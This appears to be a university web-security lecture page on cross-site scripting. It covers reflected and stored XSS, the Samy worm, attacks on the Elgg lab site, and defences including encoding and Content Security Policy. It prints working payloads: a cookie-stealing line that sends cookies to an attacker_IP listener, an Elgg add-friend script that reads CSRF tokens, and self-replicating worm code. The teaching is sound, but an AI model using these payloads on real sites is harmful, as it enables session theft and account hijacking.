---
layout: default
title: "L10 · Cross-Site Scripting"
parent: Web Security
nav_order: 2
---

# L10 · Cross-Site Scripting (XSS)
{: .no_toc }

Getting your JavaScript to run inside someone else's session on a trusted site: reflected and stored XSS, what the code can do, the self-propagating Samy worm, and the defences from filtering to Content Security Policy.
{: .fs-5 .fw-300 }

<details markdown="block">
  <summary>Table of contents</summary>
  {: .text-delta }
1. TOC
{:toc}
</details>

{: .objectives }
> - Contrast XSS with CSRF.
> - Explain reflected (non-persistent) and stored (persistent) XSS with examples.
> - List the damage XSS can do, including stealing cookies.
> - Explain how XSS bypasses CSRF secret tokens (Elgg add-friend and edit-profile attacks).
> - Explain how a self-propagating worm copies itself (DOM approach vs link approach).
> - Evaluate the countermeasures: filtering, encoding, and **CSP** (with nonces).

---

## XSS vs CSRF

| | CSRF | XSS |
|:--|:--|:--|
| Where the attacker's code runs | **Attacker's** page (different origin) | **Target site's** page (same origin) |
| Can it read the page / tokens / cookies? | No (SOP) | **Yes**: the code is trusted as the site's own |
| Path of the malicious payload | Attacker page → victim browser → server | Attacker → **server** → victim browser |
| Defeated by secret tokens? | Yes | **No**: the script reads the token |

{: .key }
> In XSS, injected code arrives **from the target website**, so the browser gives it the site's privileges: it can **read and change page content**, **read the site's cookies**, and **send requests as the user**. Basically, it can do whatever the user can do in that session.

**Samy worm** (MySpace, 2005): added "but most of all, samy is my hero" to each victim's profile, sent Samy a friend request, and **copied itself** into the viewer's profile. **One million users in 20 hours.**

## Two types of XSS

### Non-persistent (reflected)

The site echoes user input back into the response.

1. Vulnerable service: `http://www.example.com/search?input=word` shows "results for **word**".
2. Attacker tricks the victim into clicking
   `http://www.example.com/search?input=<script>alert("attack");</script>`
3. The server reflects the script into the page; it runs **in the victim's browser under example.com's origin**.

### Persistent (stored)

The attacker **stores** the payload on the server (profile, comment, post). Every user who later views it runs the code.

- These fields are meant to be **data channels**, but data can contain HTML markup and JavaScript.
- If the site doesn't sanitise input, the code reaches other users' browsers and runs with the site's privileges.

```mermaid
flowchart LR
  A["Attacker"] -- "1: save profile with script" --> S[("Target site<br/>stores profile")]
  V["Victim browser"] -- "2: view attacker's profile" --> S
  S -- "3: page + script (trusted origin)" --> V
  V -- "4: script sends requests<br/>with victim's session" --> S
```
<p class="figcap">Stored XSS: the server itself delivers the attacker's code to every viewer.</p>

## Damage

| Damage | Example |
|:--|:--|
| **Web defacing** | DOM APIs change the page (fake news article, swapped pictures) |
| **Spoofing requests** | Send HTTP requests as the user (add friend, edit profile, transfer) |
| **Stealing information** | Session cookies, personal data on the page, locally stored data |

Stealing a cookie:

```html
<script>document.write('<img src=http://attacker_IP:5555?c=' + escape(document.cookie) + '>');</script>
```

The `<img>` makes a GET to the attacker's listener with the cookie in the URL.

## XSS against Elgg (CSRF tokens enabled)

**Attack surface:** any input field that is shown to other users, e.g. Elgg's "Brief description" or "About me".

### Befriending everyone who views Samy's profile

The add-friend GET now needs `__elgg_ts` and `__elgg_token`. The injected script reads them from JavaScript variables on the page (it's the same origin):

```html
<script type="text/javascript">
window.onload = function () {
  var Ajax = null;
  var ts = "&__elgg_ts=" + elgg.security.token.__elgg_ts;
  var token = "&__elgg_token=" + elgg.security.token.__elgg_token;
  var sendurl = "http://www.xsslabelgg.com/action/friends/add?friend=47" + ts + token;
  Ajax = new XMLHttpRequest();
  Ajax.open("GET", sendurl, true);
  Ajax.setRequestHeader("Host", "www.xsslabelgg.com");
  Ajax.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
  Ajax.send();
}
</script>
```

Samy puts it in his "About me" (edit-HTML mode). When Alice views his profile, the script runs as Alice and adds Samy (GUID 47).

### Changing the viewer's profile

Build a POST to `/action/profile/edit` with `ts`, `token`, `name = elgg.session.user.name`, `description=Samy is my hero`, `accesslevel[description]=2` (public), and `guid = elgg.session.user.guid` (the **viewer's** GUID, so it works on anyone). Put it in Samy's profile; **check the script doesn't overwrite Samy's own profile** (skip if the viewer's GUID is Samy's).

## Self-propagating XSS worm

Challenge: **how can JavaScript produce a copy of itself?** Each infected profile must carry the worm.

```mermaid
flowchart LR
  ATT["Samy's profile<br/>(worm)"] -- "viewed by" --> A["Alice's profile<br/>now has worm"]
  A -- "viewed by" --> B["Bob's profile<br/>now has worm"]
  A -- "viewed by" --> C["Others…"]
  B -- "viewed by" --> D["Others…"]
```
<p class="figcap">Each victim's profile becomes a new infection source: exponential spread.</p>

| Approach | How the worm copies itself |
|:--|:--|
| **DOM approach** | Give the script an id: `<script id="worm">`. Read its body with `document.getElementById("worm").innerHTML` (inner part only, **without** the script tags), rebuild `headerTag + jsCode + tailTag`, URL-encode with `encodeURIComponent()`, and write it into the victim's description |
| **Link approach** | Inject only `<script src="http://www.example.com/xssworm.js"></script>`; the worm copies this one tag. Short and easy to update |

Details from the DOM version:

```javascript
var headerTag = "<script id=\"worm\" type=\"text/javascript\">";
var jsCode = document.getElementById("worm").innerHTML;
var tailTag = "</" + "script>";
var wormCode = encodeURIComponent(headerTag + jsCode + tailTag);
```

`"</" + "script>"` is split because a literal closing tag inside the script would end the script block early (the HTML parser sees it). `encodeURIComponent` is needed because the POST body is `application/x-www-form-urlencoded`.

## Countermeasures

| Approach | Idea | Notes |
|:--|:--|:--|
| **Filter** | Remove code from user input | Hard: many ways to embed code besides `<script>` (event handlers, URLs, …). Use libraries (e.g. **jsoup**) |
| **Encode** | Replace HTML markup with entities so it is **displayed, not executed**: `<script>` → `&lt;script&gt;` | e.g. PHP `htmlspecialchars` |
| Elgg | **HTMLawed** (customisable PHP sanitiser) + `htmlspecialchars` on output | Both filter and encode |
| **Content Security Policy** | Separate code from data | Below |

### Content Security Policy

**Fundamental problem:** XSS works because **data and code are mixed** (inline code). CSP forces them apart: **disallow inline code** and only allow **linked** scripts from approved origins.

```html
<script> … JavaScript code … </script>                    ① inline: blocked
<button onclick="this.innerHTML=Date()">The time is?</button>  ② inline: blocked
<script src="myscript.js"></script>                       ③ allowed if self is allowed
<script src="http://example.com/myscript.js"></script>     ④ allowed only if listed
```

```
Content-Security-Policy: script-src 'self' example.com https://apis.google.com
```

Only code from the page's own origin, example.com and apis.google.com runs.

**Allowing trusted inline code securely:**
- **Nonce:** `script-src 'nonce-34fo3er92d'`; `<script nonce=34fo3er92d>` runs, `<script nonce=3efsdfsdff>` doesn't. The nonce is random per response, so an attacker can't predict it.
- **Hash:** allow inline scripts whose hash is listed in the policy.

Set CSP as a response header, e.g. in PHP:

```php
<?php
  $cspheader = "Content-Security-Policy:" .
               "default-src 'self';" .
               "script-src 'self' 'nonce-1rA2345' www.example.com";
  header($cspheader);
?>
```

---

## Flashcards

{% include flashcards.html decks="l10" %}

## Check yourself

<details markdown="block">
<summary>1. Why do CSRF secret tokens fail against XSS?</summary>

The injected script runs in the target's origin, so SOP lets it read the token from the page (Elgg's JavaScript variables) and include it in the forged request.
</details>

<details markdown="block">
<summary>2. Reflected vs stored XSS: where is the payload kept, and how does the victim trigger it?</summary>

Reflected: in the URL/request; the victim must click a crafted link and the server echoes it back. Stored: on the server (profile, comment); any user who views that content runs it.
</details>

<details markdown="block">
<summary>3. In the DOM-approach worm, why is the closing tag written as "</" + "script>"?</summary>

The HTML parser ends the script block at the first literal `</script>`, even inside a JavaScript string. Splitting it keeps the rest of the code inside the block.
</details>

<details markdown="block">
<summary>4. How does CSP with nonces stop a stored XSS payload but allow the site's own inline script?</summary>

The server puts a fresh random nonce in the CSP header and in its own `<script nonce=…>` tags. Injected scripts don't carry that response's nonce (the attacker can't predict it), so the browser refuses to run them.
</details>

<details markdown="block">
<summary>5. Why is filtering harder than encoding?</summary>

There are many ways to embed code besides `<script>` (event handlers, `javascript:` URLs, malformed tags…), so a filter must anticipate them all. Encoding turns every markup character into a harmless entity, so nothing is interpreted as code.
</details>
